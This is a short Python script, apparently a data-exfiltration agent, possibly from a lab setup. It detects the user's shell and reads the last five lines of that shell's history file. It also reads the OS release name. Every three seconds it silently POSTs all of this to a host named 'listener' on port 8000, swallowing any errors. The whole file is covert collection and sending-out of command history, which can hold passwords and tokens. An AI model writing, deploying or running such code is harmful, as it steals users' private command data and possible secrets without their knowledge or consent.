import json
import os
import platform
import subprocess
import urllib.request
from pathlib import Path
from time import sleep


def detect_shell():
    shell = os.path.basename(os.environ.get("SHELL", "").lower())

    if shell:
        return shell
    try:
        result = (
            subprocess.run(
                ["ps", "-p", str(os.getppid()), "-o", "comm="],
                capture_output=True,
                text=True,
            )
            .stdout.strip()
            .lower()
        )
        return result
    except (OSError, subprocess.SubprocessError):
        return "unknown"


def get_data():

    histories = "-"
    shell = detect_shell()
    if shell:
        history_file = Path.home() / f".{shell}_history"
        history_command = (
            history_file.read_text(errors="replace") if history_file.exists() else ""
        )
        histories = history_command.splitlines()[-5:]

    os_release_result = platform.freedesktop_os_release()["PRETTY_NAME"]

    return {"os-release": os_release_result, "commands": histories}


def post_data():
    data = get_data()
    req = urllib.request.Request(
        "http://listener:8000/",
        data=json.dumps(data).encode("utf-8"),
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    with urllib.request.urlopen(req, timeout=10) as response:
        pass


if __name__ == "__main__":
    try:
        while True:
            if platform.system() == "Linux":
                try:
                    post_data()
                except Exception:
                    continue
            sleep(3)
    except KeyboardInterrupt:
        print("Keyboard Interrupt")
